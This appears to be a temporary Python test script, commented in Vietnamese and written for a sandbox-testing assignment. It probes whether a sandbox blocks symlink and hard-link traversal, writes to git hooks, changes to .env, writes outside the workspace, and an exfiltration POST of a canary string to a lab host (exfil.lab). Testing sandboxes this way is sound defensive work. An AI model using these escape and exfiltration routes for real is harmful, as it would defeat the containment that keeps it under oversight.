"""Tạm thời: tái hiện từng thao tác probe và IN RA errno/thông điệp thật của ngoại lệ,
để phân loại 'chặn thật' vs 'blocked giả' (assignment bài 3.4). Xóa sau khi lấy evidence."""
import errno
import os
import urllib.request

OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
GIT_HOOKS = os.environ.get("D24_GIT_HOOKS", os.path.join(os.getcwd(), ".git", "hooks"))


def show(name, fn):
    try:
        fn()
        print(f"{name}: KHONG LOI -> ket qua se la LEAKED")
    except Exception as e:  # noqa: BLE001 - chi de in loai loi
        en = getattr(e, "errno", None)
        ename = errno.errorcode.get(en, "") if en else ""
        print(f"{name}: {type(e).__name__} errno={en} {ename} :: {e}")


def op_symlink():
    link = os.path.join(WORKSPACE, "evil_symlink")
    try:
        os.symlink(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")
    finally:
        if os.path.lexists(link):
            os.remove(link)


def op_hardlink():
    link = os.path.join(WORKSPACE, "evil_hardlink")
    try:
        os.link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")
    finally:
        if os.path.lexists(link):
            os.remove(link)


def op_exfil():
    urllib.request.urlopen(EXFIL_URL, data=b"LOGIX_CANARY_probe", timeout=3)


def op_git_hook():
    target = os.path.join(GIT_HOOKS, "d24_persist_probe")
    existed = os.path.exists(target)
    try:
        with open(target, "w") as f:
            f.write("# marker\n")
    finally:
        if not existed and os.path.lexists(target):
            os.remove(target)


def op_envfile():
    # Thử append vao .env, nhung KHONG pha hoai: snapshot roi khoi phuc nguyen trang.
    p = os.path.join(WORKSPACE, ".env")
    original = None
    try:
        with open(p, "rb") as f:
            original = f.read()
    except OSError:
        pass
    try:
        with open(p, "a") as f:
            f.write("x")
    finally:
        if original is not None:
            try:
                with open(p, "wb") as f:
                    f.write(original)   # khoi phuc neu ghi duoc (ngoai sandbox)
            except OSError:
                pass                    # trong sandbox ghi bi chan -> .env van nguyen


def op_write_outside():
    p = os.path.expanduser("~/d24_write_outside_test.txt")
    try:
        with open(p, "w") as f:
            f.write("x")
    finally:
        if os.path.lexists(p):
            os.remove(p)


if __name__ == "__main__":
    show("symlink_traversal", op_symlink)
    show("hard_link", op_hardlink)
    show("exfiltration", op_exfil)
    show("git_hooks_persist", op_git_hook)
    show("denyWrite_envfile", op_envfile)
    show("write_outside_workspace", op_write_outside)
